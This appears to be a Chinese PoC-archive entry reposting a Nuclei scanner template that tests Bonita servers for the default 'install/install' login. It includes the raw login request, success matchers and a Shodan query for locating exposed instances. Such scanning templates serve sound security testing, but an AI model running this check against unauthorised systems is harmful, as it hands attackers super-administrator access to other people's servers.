---
title: 'bonita-default-login: Bonita - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Bonita
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bonita/bonita-default-login.yaml
biupoc_url: https://poc.biu.life/ti/p8QPlFpme05eOi9_8eWVUeMJR_y0XIrxMLkIVnTSsKKohaM8VoJNitVI4OMN1NFjPL8jTwz9hg2p_A
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/bonita/bonita-default-login.yaml
- https://community.bonitasoft.com/t/what-is-the-default-username-password-for-server-portal/10896
- https://documentation.bonitasoft.com/bonita/latest/identity/special-users
- https://stackoverflow.com/questions/36797518/bonitasoft-cant-login-as-administrator
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://nuclei-templates.com/vulnerability/dast/
- https://documentation.bonitasoft.com/bonita/latest/runtime/log-in-and-log-out
---

# bonita-default-login: Bonita - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p8QPlFpme05eOi9_8eWVUeMJR_y0XIrxMLkIVnTSsKKohaM8VoJNitVI4OMN1NFjPL8jTwz9hg2p_A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Bonita
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Bonita login was using default credentials which can led to gain super administrator access.

## PoC

```yaml
id: bonita-default-login

info:
  name: Bonita - Default Login
  author: DhiyaneshDk
  severity: high
  description: |
    Bonita login was using default credentials which can led to gain super administrator access.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-1197926023
  tags: bonita,default-login,misconfig,vuln

variables:
  username: install
  password: install

http:
  - raw:
      - |
        POST /bonita/loginservice?redirect=true&redirectUrl=%2Fbonita%2Fapps%2FappDirectoryBonita HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&_l=en

    host-redirects: true
    max-redirects: 4
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Layout Without Menu"
          - "bonitasoft.ui.services"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f3810f3c1406a48b55552d10c8a22a6e0a9eadaf4ab10dea46300e74ec63fc2002210084cff8fb9cbf8bc18e00967cef8a8abd3ecd24bd489a54c3e66819e716e18cd6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bonita-default-login-bonita-default-login.yaml`](../../pocs/2025/2025_bonita-default-login-bonita-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bonita/bonita-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/bonita/bonita-default-login.yaml
- https://community.bonitasoft.com/t/what-is-the-default-username-password-for-server-portal/10896
- https://documentation.bonitasoft.com/bonita/latest/identity/special-users
- https://stackoverflow.com/questions/36797518/bonitasoft-cant-login-as-administrator
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://nuclei-templates.com/vulnerability/dast/
- https://documentation.bonitasoft.com/bonita/latest/runtime/log-in-and-log-out
